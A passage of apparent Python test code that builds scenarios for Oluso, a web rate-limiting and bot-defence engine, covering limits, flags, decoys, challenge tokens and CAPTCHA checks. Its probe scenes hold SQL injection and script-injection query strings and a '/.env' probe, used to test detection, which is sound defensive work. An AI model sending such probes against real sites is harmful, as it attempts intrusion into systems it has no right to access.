                rule("acme/debugger", debug, {"path": "/", "query": "XDEBUG_SESSION_START=1"}, weight=10)]}),
            ("origin", "A local rule that was shared upstream runs once", {**community, "rules": [
                rule("acme/debugger", {"field": "query:XDEBUG_SESSION", "op": "exists"},
                     {"path": "/", "query": "XDEBUG_SESSION=1"}, weight=10,
                     origin={"id": "oluso/debugger-session", "fingerprint": "0b591a4460a189e4"})]})):
        scene = Scene(name, about, policy(), data)
        for given in shipped:
            scene.decide(**given)
        found.append(scene)
    return found + [trust, unknown, states]


# Counters

def limits() -> List[Scene]:
    found = []

    def many(name: str, about: str, policy_: dict, visits, **options):
        """visits: dicts of visit() arguments, or a number of seconds to wait."""
        scene = Scene(name, about, policy_, target_salt=SALT, **options)
        for given in visits:
            if isinstance(given, (int, float)):
                scene.wait(given)
            else:
                scene.visit(**given)
        found.append(scene)
        return scene

    apps = ("Alpha", "Bravo", "Charlie", "Delta", "Echo", "Foxtrot")

    def agent(n: int) -> str:  # a client is its software and major version, so each app needs a name of its own
        return f"{apps[n]}/1.0"

    subjects = {
        "ip": [{"ip": ALICE}, {"ip": BOB}], "ip_network": [{"ip": ALICE}, {"ip": BOB}, {"ip": EVE}],
        "fingerprint": [{"ip": ALICE}, {"ip": EVE}, {"headers": {"User-Agent": agent(1)}}],
        "session": [{"headers": chrome_headers(Cookie=f"sid={s}")} for s in ("a", "b", "REDACTED")],
        "target": [{"target": "Alice"}, {"target": " \uff41lice "}, {"target": "bob"}, {}],
        "all": [{"ip": ALICE}, {"ip": EVE}], "card": [{"keys": {"card": "c1"}}, {"keys": {"card": "c2"}}, {}]}
    for by, given in subjects.items():
        many(f"by_{by}", f"A limit counted by {by}, over its window", policy(
            session_keys=["sid"], keys={"card": {}}, actions={"default": {"limits": [
                limit("cap", by, 2, 60, verdict="hold")]}}),
            given * 3 + [58] + given[:1] + [2] + given[:1])
    for by in ("ip_fingerprints", "fingerprint_ips", "target_ips", "ip_objects", "fingerprint_objects",
               "session_clients"):
        many(f"by_{by}", f"The two-part name {by}", policy(session_keys=["sid"], global_limits=[limit("cap", by, 2)]), [
            {"ip": f"203.0.113.{n % 4}", "path": f"/orders/{n % 5}", "target": f"user{n % 3}",
             "headers": {"User-Agent": agent(0 if by.startswith("fingerprint") else n % 6), "Cookie": "sid=s"}}
            for n in range(12)])

    nets = ("192.0.2.1", "198.51.100.1", "203.0.113.1", "2001:db8:1::1")
    for distinct in ("ip", "ip_network", "fingerprint", "client", "session", "target", "object", "path", "card"):
        by = {"ip": "all", "ip_network": "fingerprint"}.get(distinct, "ip")
        many(f"distinct_{distinct}", f"A limit on how many different values of {distinct} one sender uses", policy(
            session_keys=["sid"], keys={"card": {}}, actions={"default": {"limits": [
                limit("spread", by, 2, distinct=distinct)]}}), [
                {"ip": nets[n % 4] if by != "ip" else ALICE, "path": f"/orders/{n % 4}",
                 "target": f"user{n % 4}", "keys": {"card": f"c{n % 4}"},
                 "headers": {"User-Agent": agent(0 if by == "fingerprint" else n % 4),
                     "Cookie": f"sid=s{n % 4}"}} for n in (0, 0, 1, 1, 2, 3, 0)])

    many("objects", "The records a request names", policy(global_limits=[
        limit("harvest", "ip", 6, distinct="object")]), [
            {"path": "/orders/5"}, {"path": "/orders/5.json"}, {"path": "/orders/6/items/7"},
            {"path": "/orders", "query": "id=1,2,3"}, {"path": "/orders", "query": "order_id=9&userId=4"},
            {"path": "/u/0f8fad5b-d9cb-469f-a165-70867728950e"}, {"path": "/c/cus_n8f2klm9q"},
            {"path": "/graphql", "method": "POST", "headers": chrome_headers(**JSON),
             "body": '{"query": "q", "variables": {"id": 77, "name": "x"}, "account_id": "88"}'}, {"path": "/about"}])
    many("ipv6", "IPv6 addresses count by /64, and mapped IPv4 as IPv4",
        policy(global_limits=[limit("cap", "ip", 2)]), [
        {"ip": ip} for ip in ("2001:db8::1", "2001:db8::ffff:2", "2001:0DB8:0:0:1::1", "2001:db8:0:1::1",
                              "::ffff:203.0.113.10", ALICE, ALICE, "junk", "")])
    many("network_prefixes", "The size of a network block, and its flag, which a person can pass", policy(
        network_prefixes={"ipv4": 28, "ipv6": 40}, routes=[{"name": "hook", "path_prefix": "/hook", "kind": "machine"}],
        global_limits=[limit("block", "ip_network", 2, 60, verdict="block", flag_ttl=300)]), [
            {"ip": ip} for ip in ("203.0.113.1", "203.0.113.2", "203.0.113.3", "203.0.113.17", "2001:db8:100::1",
                                  "2001:db8:1ff::1", "2001:db8:1aa::1", "2001:db8:200::1", "203.0.113.4")] + [
            {"ip": "203.0.113.5", "path": "/hook"}, 70, {"ip": "203.0.113.5"}, 300, {"ip": "203.0.113.5"}],
            challenge_secret=SECRET)

    login = {"path": "/login", "method": "POST"}
    many("outcome_failure", "Failures by status, over a cap and a ratio", policy(global_limits=[
        limit("failures", "ip", 3, outcome="failure", min_failure_ratio=0.5, flag_ttl=60)]), [
            dict(login, status=s) for s in (401, 200, 200, 403, 200, 200, 422, 401, 401, 429, 401, 200)] + [70,
            dict(login)])
    many("outcome_statuses", "The statuses that count as failures and as not found", policy(
        failure_statuses=[401, 419], not_found_statuses=[404, 410], global_limits=[
            limit("failed", "ip", 2, outcome="failure"), limit("missing", "ip", 2, outcome="not_found"),
            limit("broken", "ip", 2, outcome="error")],
        actions={"form": {"failure_statuses": [200]}}), [
            {"status": s} for s in (403, 419, 401, 410, 404, 500, 503)] + [
            {"ip": BOB, "action": "form", "status": s} for s in (200, 401, 200, 302)] + [{"ip": BOB}])
    many("outcome_named", "Outcomes the app names, and what each counts as", policy(
        outcomes={"declined": "failure", "paid": "success"},
        global_limits=[limit("declines", "ip", 2, outcome="declined"), limit("failures", "ip", 4, outcome="failure"),
                       limit("missing", "ip", 1, outcome="not_found")]), [
            {"outcome": o, "status": 200} for o in ("declined", "failure", "success", "paid", "declined", "failure",
                                                    "not_found", "no-such-outcome")] + [{}])
    many("outcome_distinct", "Different accounts that fail from one address", policy(global_limits=[
        limit("spray", "ip", 3, distinct="target", outcome="failure", min_failure_ratio=0.6)]), [
            dict(login, target=f"user{n}", status=401 if n % 4 else 200) for n in range(8)])
    many("learned_keys", "A key the app learns while it answers", policy(keys={"card": {}}, outcomes={
        "declined": "failure"}, global_limits=[limit("cards", "ip", 2, distinct="card", outcome="declined")]), [
            {"path": "/pay", "method": "POST", "outcome": "declined", "status": 402, "learned": {"card": f"c{n}"}}
            for n in (1, 1, 2, 3)] + [{"path": "/pay"}])
    many("confirmed_by", "Attempts nobody confirmed, over a cap and a ratio", policy(keys={"phone": {
        "normalize": "digits"}}, outcomes={"verified": "success"}, actions={
            "send": {"limits": [limit("unverified", "ip", 3, confirmed_by="verified", min_unconfirmed_ratio=0.6)]},
            "verify": {}}), [
                {"path": "/send", "action": "send"}, {"path": "/verify", "action": "verify", "outcome": "verified"},
                *[{"path": "/send", "action": "send"} for _ in range(5)],
                *[{"path": "/verify", "action": "verify", "outcome": "verified"} for _ in range(3)],
                *[{"path": "/send", "action": "send"} for _ in range(3)]])
    many("min_distinct", "A limit that needs several senders behind it", policy(keys={"code": {}}, global_limits=[
        limit("shared", "target", 3, distinct="ip", min_distinct=3), limit("failing", "target", 3, outcome="failure",
                                                                         distinct="client", min_distinct=2)]), [
            {"target": "alice", "ip": f"203.0.113.{n % 5}", "status": 401,
             "headers": {"User-Agent": agent(n % 3)}} for n in range(9)])
    many("surge", "A surge past the usual rate of the whole endpoint", policy(
        actions={"default": {"limits": [
            limit("surge", "all", 3, 60, surge_factor=2, baseline_windows=3),
            limit("fail-surge", "all", 2, 60, outcome="failure", surge_factor=1.5, baseline_windows=2)]}}), [
            v for burst in (3, 5, 9, 2, 12) for v in [{"status": 401 if n % 2 else 200} for n in range(burst)] + [45]])
    many("spare", "Who an endpoint-wide limit spares", policy(outcomes={"paid": "success"}, global_limits=[
        limit("attack", "all", 4, outcome="failure", spare={"min_trust": 3, "within": 3600})]), [
            {"ip": ALICE, "status": 200}, *[{"ip": f"198.51.100.{n}", "status": 401} for n in range(5)], {"ip": ALICE},
            {"ip": BOB}, {"ip": BOB, "account": {"identity_verified": True}}, {"ip": BOB, "account": {}}, 3600,
            {"ip": ALICE, "status": 401}])
    many("spare_outcome", "Spared by an outcome the app named", policy(outcomes={"paid": "success"}, global_limits=[
        limit("attack", "all", 3, spare={"within": 600, "outcome": "paid"})]), [
            {"ip": ALICE, "outcome": "paid"}, {"ip": BOB, "outcome": "success"}, {"ip": EVE}, {"ip": EVE},
            {"ip": ALICE}, {"ip": BOB}])
    many("passable", "Limits a solved challenge lifts, and ones it doesn't", policy(global_limits=[
        limit("soft", "ip", 1, passable=True), limit("firm", "ip", 3)]), [{} for _ in range(5)],
        challenge_secret=SECRET)
    many("passable_without_a_secret", "With no challenge secret nothing is passable", policy(global_limits=[
        limit("soft", "ip", 1, passable=True)]), [{} for _ in range(3)])
    many("machine_routes", "A machine route's callers meet only its action's limits", policy(
        routes=[{"name": "hook", "path_prefix": "/hook", "kind": "machine", "action": "hook"}],
        actions={"hook": {"limits": [limit("hook-rate", "ip", 3)]}}, global_limits=[limit("rate", "ip", 1)]),
        [{"path": "/hook"} for _ in range(5)] + [{}, {}])
    return found


def flags() -> List[Scene]:
    found = []
    for by, who in (("ip", {}), ("fingerprint", {}), ("session", {"headers": chrome_headers(Cookie="sid=a")}),
                    ("card", {"keys": {"card": "c1"}})):
        for verdict in ("challenge", "hold", "block"):
            scene = Scene(f"{by}_{verdict}", f"A {verdict} flag set by a limit on {by}: who it follows, and its end",
                policy(
                session_keys=["sid"], keys={"card": {}}, actions={"pay": {"limits": [
                    limit("cap", by, 1, 10, verdict=verdict, flag_ttl=100)]}, "other": {}}), challenge_secret=SECRET)
            for _ in range(2):
                scene.visit("/pay", action="pay", **who)
            scene.wait(20)
            scene.visit("/other", action="other", **who)
            scene.visit("/pay", action="pay", ip=EVE, **who)
            scene.visit("/pay", action="pay", **{**who, "headers": {
                "User-Agent": "ExampleApp/1", **({"Cookie": "sid=a"} if by == "session" else {})}})
            scene.wait(100)
            scene.visit("/pay", action="pay", ip=EVE, **who)
            found.append(scene)

    ranking = Scene("ranking", "A weaker flag never replaces a stronger one that still runs", policy(actions={
        "a": {"limits": [limit("weak", "ip", 1, 5, flag_ttl=300, passable=True)]},
        "b": {"limits": [limit("strong", "ip", 1, 5, flag_ttl=50, verdict="block")]},
        "c": {"limits": [limit("firm", "ip", 1, 5, flag_ttl=100)]}}), challenge_secret=SECRET)
    for action in ("a", "a", "c", "c", "b", "b", "a", "a"):
        ranking.decide(action=action)
    for seconds in (10, 45, 60, 300):
        ranking.wait(seconds)
        ranking.decide()

    decoy = Scene("decoy", "A decoy flags the address mildly and the client firmly, until a second client is caught",
        policy(
        address_flag_verdict="challenge", decoy_flag_ttl=600, session_keys=["sid"],
        routes=[{"name": "trap", "path_prefix": "/trap/", "decoy": True}]), challenge_secret=SECRET)
    other = {"User-Agent": "ExampleApp/1", "Accept-Language": "en"}
    decoy.visit("/trap/", headers=chrome_headers(Cookie="sid=a; sid=b"), status=404)
    decoy.visit("/")
    decoy.visit("/", headers=other)
    decoy.visit("/", headers=chrome_headers(Cookie="sid=b"), ip=BOB)
    decoy.visit("/trap/x", headers=other)
    decoy.visit("/", headers={"User-Agent": "ExampleApp/2"})
    decoy.wait(601)
    decoy.visit("/")

    probes = Scene("probe_limit", "A sender stopped again and again for what it sends stays blocked", policy(
        probe_limit=3, probe_window=60, probe_flag_ttl=600, session_keys=["sid"]))
    sid = chrome_headers(Cookie="sid=a")
    for query in ("id=1%27+OR+1=1--", "id=%3Cscript%3E", "id=1+UNION+SELECT+1,2,3--", "id=5", "id=1;DROP+TABLE+a"):
        probes.visit("/items", query=query, headers=sid)
    probes.visit("/", ip=BOB, headers=sid)
    probes.wait(700)
    probes.visit("/", headers=sid)

    error = Scene("error_probe", "A probe the app answers with a server error flags its sender", policy(
        mode="shadow", probe_flag_ttl=600, session_keys=["sid"]))
    error.visit("/items", query="id=5", status=500)
    error.visit("/items")
    error.visit("/items", query="id=5%27", status=500, headers=sid)
    error.visit("/items", headers=sid)
    error.visit("/items", ip=BOB, headers=sid)

    sites = [{"policy": policy(mode=mode, caught_elsewhere={"verdict": verdict, "ttl": 3600}, routes=[
        {"name": "home", "hosts": [host], "path_prefix": "/"}]), "store": 0} for host, mode, verdict in (
            ("shop.example.com", "enforce", "challenge"), ("pay.example.com", "enforce", "hold"),
            ("trial.example.com", "shadow", "challenge"))]
    hosts = ("shop.example.com", "pay.example.com", "trial.example.com")
    shared = Scene("caught_elsewhere", "An address caught on one site meets a verdict on the others; a trial's catches "
                                       "count only for other trials", engines=sites)
    for ip, caught in ((ALICE, 0), (EVE, 2)):
        shared.visit("/.env", host=hosts[caught], engine=caught, ip=ip, status=404, query="id=1%27+OR+1=1--")
        for index, host in enumerate(hosts):
            shared.visit("/", host=host, engine=index, ip=ip)
    shared.visit("/", host=hosts[1], engine=1, ip=BOB, headers={"User-Agent": "curl/8.5.0"})
    shared.wait(3601)
    for index, host in enumerate(hosts):
        shared.visit("/", host=host, engine=index)
    return found + [ranking, decoy, probes, error, shared]


def keys() -> List[Scene]:
    spec = {"phone": {"normalize": "digits"}, "area": {"prefix_of": "phone", "digits": 4}, "card": {},
            "code": {"normalize": "text"}}
    hashes = Scene("normalize", "How a key's value is read, and what can't be", policy(
        keys=spec, global_limits=[limit("areas", "area", 3)]), target_salt=SALT)
    for value in ("+44 7700 900123", "447700900123", "(212) 555-0100", 447700900123,
                  "\uff14\uff14\uff17\uff17\uff10\uff10",
                  "12", "", None,
                  ["447700900123"], True, "no digits"):
        hashes.decide(keys={"phone": value})
    for value in ("  Save10 ", "save10", "\uff33\uff21\uff36\uff25\uff11\uff10", 10, "x" * 3000, {"a": 1},
        "caf\u00e9", "cafe\u0301"):
        hashes.decide(keys={"code": value, "undeclared": "x"})
    listed = Scene("key_values", "The values an action accepts for a key", policy(keys=spec, actions={
        "send": {"key_values": {"area": ["44", "1212"]}}, "pay": {"key_values": {"card": ["visa", "Test Card"]}}}))
    for value in ("+447700900123", "+12125550100", "+13125550100", "882", "4", ["44"], None):
        listed.decide("/send", "POST", action="send", keys={"phone": value})
    for value in ("visa", "VISA ", "test card", "amex", {"a": 1}, ""):
        listed.decide("/pay", "POST", action="pay", keys={"card": value})
    listed.decide("/pay", "POST", action="pay")
    sessions = Scene("sessions", "Which sessions a request carries", policy(session_keys=["sid", "authorization"],
                                                                          global_limits=[limit("s", "session", 2)]))
    for cookie in ("sid=a", "sid=b; sid=a", "SID=a", "sid=", "sid=REDACTED", "; ".join(f"sid=j{i}" for i in range(12))):
        sessions.decide(headers=chrome_headers(Cookie=cookie))
    sessions.decide(headers=chrome_headers(Cookie="sid=c", Authorization="Bearer abc", sid="a"))
    return [hashes, listed, sessions]


# Challenges

def _challenge_policy(**extra) -> dict:
    return policy(challenge={"difficulty": 8, "token_ttl": 120, "pass_ttl": 600, "max_uses": 3, **extra},
                  global_limits=[limit("soft", "ip", 1, 3600, passable=True)])


def _with_pass(name: str = "p1", **extra) -> dict:
    return chrome_headers(Cookie=f"{PASS_COOKIE}={{{{{name}}}}}", **extra)


def challenges() -> List[Scene]:
    def scene(name, about, policy_=None):
        made = Scene(name, about, policy_ or _challenge_policy(), challenge_secret=SECRET)
        made.decide()
        made.decide()  # over the soft limit: a challenge from here on
        return made

    def earn(made, token="t1", name="p1", **request):
        given = made.request(**request)
        made.add("issue", request=given, save=token)
        made.add("submit", request=given, token=f"{{{{{token}}}}}", answer={"solve": 8}, save=name)

    flow = scene("flow", "Issue, solve, and pass, until the pass runs out of uses")
    earn(flow)
    for _ in range(4):
        flow.decide(headers=_with_pass())
    age = scene("pass_ttl", "A pass ends after pass_ttl")
    earn(age)
    age.decide(headers=_with_pass())
    age.wait(595)
    age.decide(headers=_with_pass())
    age.wait(10)
    age.decide(headers=_with_pass())
    other = scene("another_client", "A pass opens nothing for another address or browser, or once changed")
    earn(other)
    for ip in (BOB, EVE):
        for _ in range(2):
            other.decide(ip=ip, headers=_with_pass())
    other.decide(headers={"User-Agent": "ExampleApp/1", "Cookie": f"{PASS_COOKIE}={{{{p1}}}}"})
    other.decide(headers=chrome_headers(Cookie=f"{PASS_COOKIE}={{{{p1}}}}0"))
    other.decide(headers=chrome_headers(Cookie=f"{PASS_COOKIE}=junk; {PASS_COOKIE}={{{{p1}}}}"))
    reuse = scene("one_pass_per_token", "Each token earns one pass, within its own time")
    given = reuse.request()
    earn(reuse)
    reuse.add("submit", request=given, token="{{t1}}", answer={"solve": 8})
    reuse.add("issue", request=given, save="t2")
    reuse.wait(121)
    reuse.add("submit", request=given, token="{{t2}}", answer={"solve": 8})
    reuse.add("issue", request=given, save="t3")
    reuse.add("submit", request=reuse.request(ip=BOB), token="{{t3}}", answer={"solve": 8})
    reuse.add("submit", request=reuse.request(headers={"User-Agent": "ExampleApp/1"}), token="{{t3}}",
        answer={"solve": 8})
    reuse.add("submit", request=given, token="{{t3}}", answer={"solve": 8}, save="p3")
    wrong = scene("wrong_answers", "Five wrong answers end a token")
    given = wrong.request()
    wrong.add("issue", request=given, save="t1")
    for answer in ({"wrong": 8}, "not an answer", {"wrong": 8}, None, {"wrong": 8}, 7, {"wrong": 8}, {"solve": 8}):
        wrong.add("submit", request=given, token="{{t1}}", answer=answer)
    for token in ("junk", "", 5, "v1.a.b.c.d.e.f", "{{t1}}x"):
        wrong.add("submit", request=given, token=token, answer="0")
    rising = scene("rising_difficulty", "A client that solves again and again gets harder puzzles",
                   _challenge_policy(max_uses=1))
    headers = chrome_headers()
    for n in range(1, 12):
        given = rising.request(headers=headers)
        rising.add("issue", request=given, save=f"t{n}")
        rising.add("submit", request=given, token=f"{{{{t{n}}}}}", answer={"solve": 8 + (n - 1) // 5}, save=f"p{n}")
        headers = _with_pass(f"p{n}")
    firm = Scene("firm_limit", "A limit that isn't passable takes no pass", policy(challenge={"difficulty": 8},
                 global_limits=[limit("firm", "ip", 1, 3600)]), challenge_secret=SECRET)
    firm.decide()
    earn(firm)
    firm.decide()
    firm.decide(headers=_with_pass())
    none = Scene("no_secret", "With no secret there are no challenges", _challenge_policy())
    none.add("issue", request=none.request())
    none.add("submit", request=none.request(), token="junk", answer="1")
    return [flow, age, other, reuse, wrong, rising, firm, none]


def python_tokens() -> List[Scene]:
    """Tokens and passes that Python issued. JavaScript must take the good ones, and refuse the rest."""
    config = load_policy(_challenge_policy()).challenge
    count = [0]

    def fixed(size):
        count[0] += 1
        return f"{count[0]:0{size * 2}x}"

    def issue(ip=ALICE, at=NOW, site="*", secret=SECRET, conf=config):
        issuer = Challenges(secret.encode(), MemoryStore(), lambda: at)
        req = Request.build("GET", HOST, "/", chrome_headers(), ip=ip)
        with mock.patch("oluso.challenge.secrets.token_hex", fixed):
            token = issuer.issue(req, site, conf)["token"]
            answer = solve(token, 8)
            return token, answer, issuer.solve(req, site, conf, token, answer)

    token, answer, cookie = issue()
    parts, pieces = token.split("."), cookie.split(".")
    v6_token, v6_answer, v6_cookie = issue(ip="2001:db8::1")

    def changed(items, index, value):
        return ".".join(value if i == index else p for i, p in enumerate(items))

    good = Scene("token", "A token that Python issued earns a pass, once, and the pass works", _challenge_policy(),
                 challenge_secret=SECRET)
    given = good.request()
    good.decide()
    good.decide()
    good.add("submit", request=given, token=token, answer=almost(token, 8))
    good.add("submit", request=given, token=token, answer=answer, save="p1")
    good.add("submit", request=given, token=token, answer=answer)
    good.decide(headers=_with_pass())
    six = "2001:db8::ffff"  # the same /64 as the address the token went to
    good.add("submit", request=good.request(ip=six), token=v6_token, answer=v6_answer, save="p2")

    bad = Scene("token_refused", "Tokens from Python that must be refused: changed, expired, or another client's",
                _challenge_policy(), challenge_secret=SECRET)
    for forged in (changed(parts, 0, "v2"), changed(parts, 2, str(NOW + 1)), changed(parts, 3, "1"),
                   changed(parts, 4, "0" * 16), changed(parts, 5, "f" * 16), changed(parts, 6, "0" * 32),
                   token.upper(), token + ".", ".".join(parts[:6]), " " + token, token + "\n"):
        bad.add("submit", request=given, token=forged, answer=solve(forged, 8))
    bad.add("submit", request=bad.request(ip=BOB), token=token, answer=answer)
    bad.add("submit", request=bad.request(headers={"User-Agent": "ExampleApp/1"}), token=token, answer=answer)
    for options in ({"secret": "another secret of 32 characters."}, {"site": "app.example.com"}, {"at": NOW + 500}):
        foreign, right, _ = issue(**options)
        bad.add("submit", request=given, token=foreign, answer=right)
    bad.at = NOW + 120
    bad.add("submit", request=given, token=token, answer=answer, save="p1")  # the last second it's good
    late, late_answer, _ = issue()
    bad.add("submit", request=given, token=late, answer=late_answer)

    passes = Scene("pass", "Passes that Python issued: the good one works until its uses run out", _challenge_policy(),
                   challenge_secret=SECRET)
    passes.decide()
    passes.decide()

    def carry(value, **request):
        passes.decide(**{"headers": chrome_headers(Cookie=f"{PASS_COOKIE}={value}"), **request})
    for forged in (changed(pieces, 0, "v2"), changed(pieces, 2, str(NOW + 1)), changed(pieces, 3, "0" * 16),
                   changed(pieces, 4, "f" * 16), changed(pieces, 5, "0" * 32), cookie.upper(), token,
                   issue(secret="another secret of 32 characters.")[2], issue(site="app.example.com")[2],
                   issue(at=NOW + 500)[2]):
        carry(forged)
    for _ in range(4):
        carry(cookie)
    for _ in range(2):
        carry(cookie, ip=BOB)
    for _ in range(2):
        carry(v6_cookie, ip=six)
    old = issue()[2]
    passes.at = NOW + 600
    carry(old)
    carry(old)
    # A pass names its run, so the puzzles of one that keeps solving on Python and JavaScript alike keep rising.
    passes.add("issue", request=passes.request(headers=chrome_headers(Cookie=f"{PASS_COOKIE}={old}")), save="t1")
    return [good, bad, passes]


SITE_KEYS = {"turnstile": "0x4AAAAAAATestSiteKey", "hcaptcha": "10000000-aaaa-bbbb-cccc-000000000001",
             "recaptcha_v2": "6LtestSiteKeyForVersionTwo", "recaptcha_v3": "6LtestSiteKeyForVersionThree"}
PROVIDER_SECRET = "a test provider secret"


def provider_scenes() -> List[Scene]:
    found = []

    def scene(name, about, provider, options=None, secret=PROVIDER_SECRET, **challenge):
        made = Scene(f"{provider}_{name}", about, _challenge_policy(provider={
            "name": provider, "site_key": SITE_KEYS[provider], "hosts": [HOST, "*.shop.example.com"],
            **(options or {})},
            **challenge), challenge_secret=SECRET, provider_secrets={provider: secret})
        made.decide()
        made.decide()
        found.append(made)
        return made

    count = [0]

    def ask(made, reply, status=200, provider_token=None, token=None, save=None, **request):
        """One token, and one answer from the provider about it."""
        count[0] += 1
        name = f"t{count[0]}"
        given = made.request(**request)
        if token is None:
            made.add("issue", request=given, save=name)
        if isinstance(reply, dict):
            reply = {k: v.replace("{{cdata}}", f"{{{{{name}.cdata}}}}") if isinstance(v, str) else v for k,
                v in reply.items()}
            reply = json.dumps(reply)
        made.add("submit", request=given, token=token or f"{{{{{name}}}}}",
                 provider_token=f"provider-token-{count[0]}" if provider_token is None else provider_token,
                 reply=reply if reply == "unreachable" else {"status": status, "body": reply}, save=save)
        return name

    for provider in SITE_KEYS:
        extra = {"turnstile": {"action": "oluso", "cdata": "{{cdata}}"},
                 "recaptcha_v3": {"action": "oluso", "score": 0.9}}.get(provider, {})
        good = {"success": True, "hostname": HOST, **extra}
        flow = scene("flow", f"A person passes {provider}, and the pass works", provider)
        name = ask(flow, good, save="p1")
        flow.decide(headers=_with_pass())
        ask(flow, good, token=f"{{{{{name}}}}}")  # the token has earned its pass
        flow.add("submit", request=flow.request(), token=f"{{{{{name}}}}}", answer={"solve": 8})  # no puzzle here
        refused = scene("refused", f"Answers from {provider} that earn nothing", provider,
                        {"max_checks_per_client_minute": 1000})
        for reply in ({**good, "success": False, "error-codes": ["invalid-input-response"]}, {**good,
            "success": "true"},
                      {**good, "success": 1}, {**good, "hostname": "evil.example.net"}, {**good, "hostname": ""},
                      {**good, "hostname": None}, {**good, "hostname": "not-provided"}, {**good, "action": "other"},
                      {**good, "cdata": "0" * 32}, {**good, "score": 0.1}, {**good, "score": True}, {**good,
                      "score": "0.9"},
                      "[]", "not json", "", "unreachable"):
            ask(refused, reply)
        for status in (302, 400, 500):
            ask(refused, good, status=status)
        ask(refused, {**good, "hostname": "EU.shop.example.com."}, save="p1")
        for junk in ("", "a b", "caf\u00e9", "x" * 9000):
            ask(refused, good, provider_token=junk)
        sent = scene("send_ip", f"What Oluso sends {provider} with send_ip, and with text to escape", provider, {
            "send_ip": True})
        ask(sent, good, provider_token="a+b&c=d/e%20~!'()*")
        ask(sent, good, ip="2001:db8::1")
        ask(sent, good, ip="")

    reused = scene("reused_token", "A provider's token is taken once, and calls are capped", "hcaptcha", {
        "max_checks_per_client_minute": 3})
    good = {"success": True, "hostname": HOST}
    for token in ("same", "same", "b", "c", "d"):
        ask(reused, good, provider_token=token)
    reused.wait(60)
    ask(reused, good, provider_token="e")
    puzzle = scene("allow_puzzle", "With allow_puzzle the puzzle works beside the provider", "turnstile", {
        "allow_puzzle": True, "size": "compact"})
    puzzle.add("issue", request=puzzle.request(), save="t0")
    puzzle.add("submit", request=puzzle.request(), token="{{t0}}", answer={"solve": 8}, save="p0")
    puzzle.decide(headers=_with_pass("p0"))
    score = scene("min_score", "A score just under and at the policy's floor", "recaptcha_v3", {"min_score": 0.7})
    for value in (0.69, 0.7, 1):
        ask(score, {"success": True, "hostname": HOST, "action": "oluso", "score": value})
    test_keys = scene("test_keys", "A published test secret, which answers for no real host", "turnstile", {
        "test_keys": True}, secret="1x0000000000000000000000000000000AA")
    ask(test_keys, {"success": True, "hostname": "example.com"}, provider_token="XXXX.DUMMY.TOKEN.XXXX")
    ask(test_keys, {"success": True, "hostname": "example.com"}, provider_token="XXXX.DUMMY.TOKEN.XXXX")
    return found


# The Runtime

def runtime() -> List[Scene]:
    found = []

    def scene(name, about, policy_=None, rulepack=None, **settings):
        made = Scene(name, about,
            engines=[{"policy": policy_ or policy(), **({"rulepack": rulepack} if rulepack else {}),
                                            "settings": settings}], event=False)
        found.append(made)
        return made

    def handle(made, path="/", method="GET", remote="192.0.2.1", headers=None, query="", save=None, **extra):
        call = {"method": method, "host": HOST, "path": path, "query": query, "remote": remote,
                "headers": [[k, v] for k, v in (headers if isinstance(headers, list) else
                                                {**chrome_headers(), **(headers or {})}.items())]}
        for key in ("body", "body_complete", "scheme", "named_client", "edge_headers", "fragment"):
            if key in extra:
                call.setdefault("options", {})[key] = extra.pop(key)
        return made.add("handle", call=call, save=save, **extra)

    forwarded = (None, "", "198.51.100.7", "10.9.9.9, 198.51.100.7", "198.51.100.7, 192.0.2.2", "192.0.2.3, 192.0.2.2",
                 "junk, 198.51.100.7", "198.51.100.7, junk", "198.51.100.7:4000", "2001:db8::7", " 198.51.100.7 ",
                 "::ffff:198.51.100.7")
    client = scene("client_ip", "The client's address, behind a proxy that is ours and one that isn't",
                   TRUSTED_PROXIES=["192.0.2.0/24", "2001:db8:f::/48"])
    for remote in ("192.0.2.1", "203.0.113.1", "2001:db8:f::1", "", "/run/app.sock"):
        for value in forwarded:
            handle(client, remote=remote, headers={} if value is None else {"X-Forwarded-For": value})
    handle(client, headers=[["User-Agent", "a"], ["X-Forwarded-For", "198.51.100.1"], ["X-Forwarded-For",
        "198.51.100.2"]],
           headers_read=True)
    socket = scene("socket_peer", "A proxy on the same host, over a socket", TRUST_SOCKET_PEER=True)
    for remote in ("", "/run/app.sock", "203.0.113.1"):
        handle(socket, remote=remote, headers={"X-Forwarded-For": "198.51.100.7"})
    edge = scene("edge_headers", "Country, ASN, and scheme count only from our own proxy",
        TRUSTED_PROXIES=["192.0.2.1/32"],
                 CLIENT_IP_HEADER="CF-Connecting-IP", COUNTRY_HEADER="HTTP_CF_IPCOUNTRY", ASN_HEADER="X-ASN")
    for remote in ("192.0.2.1", "203.0.113.1"):
        for country, asn, scheme in (("DE", "64500", "https"), ("A-LONG-COUNTRY", "AS64500", "HTTP, https"), ("",
            " 7 ", "ftp")):
            handle(edge, remote=remote, scheme="http", headers={
                "CF-Connecting-IP": "198.51.100.7", "X-Forwarded-For": "198.51.100.8", "CF-IPCountry": country,
                "X-ASN": asn, "X-Forwarded-Proto": scheme})
    handle(edge, remote="198.51.100.9", named_client=True, headers={"CF-IPCountry": "DE", "X-ASN": "64500"})
    handle(edge, remote="198.51.100.9", named_client=True, edge_headers=True, headers={"CF-IPCountry": "DE",
        "X-ASN": "64500"})

    fields = scene("target_and_keys", "The account and the keys that a request names", policy(
        keys={"card": {}, "phone": {"normalize": "digits"}, "api_key": {}}, global_limits=[limit("t", "target", 2)]),
        KEY_FIELDS={"card": ["card", "card_id"], "phone": ["phone"], "undeclared": ["x"]},
        KEY_HEADERS={"api_key": "X-API-Key"}, TARGET_SALT=SALT)
    boundary = {"Content-Type": 'multipart/form-data; boundary="B"'}
    for headers, body in ((JSON, '{"username": "alice", "card": 5, "phone": "+44 7700 900123"}'),
                          (JSON, '{"username": "  ", "email": "a@example.com", "card": " ", "card_id": "c9"}'),
                          (JSON, '{"username": 5, "phone": true}'), (JSON, "[1]"), (JSON, '{"username": "a'),
                          (FORM, "username=alice&username=bob&card=&card_id=c1"), (FORM, "email=a%2Bb%40example.com"),
                          (boundary,
                          '--B\r\nContent-Disposition: form-data; name="username"\r\n\r\ncarol\r\n--B--\r\n'),
                          ({"Content-Type": "text/plain"}, "username=alice"),
                          ({"Content-Type": "APPLICATION/JSON; charset=utf-8", "X-API-Key": "k1"},
                          '{"email": "a@example.com"}')):
        handle(fields, "/login", "POST", headers=headers, body=body)

    outcomes = scene("outcomes", "Outcomes from the app's response, and ones the policy doesn't declare", policy(
        outcomes={"declined": "failure"}, keys={"card": {}}, global_limits=[limit("d", "ip", 2, outcome="declined")]))
    for outcome, card in (("declined", "c1"), ("made-up", None), ("declined", None), (None, None)):
        of = handle(outcomes, "/pay", "POST")
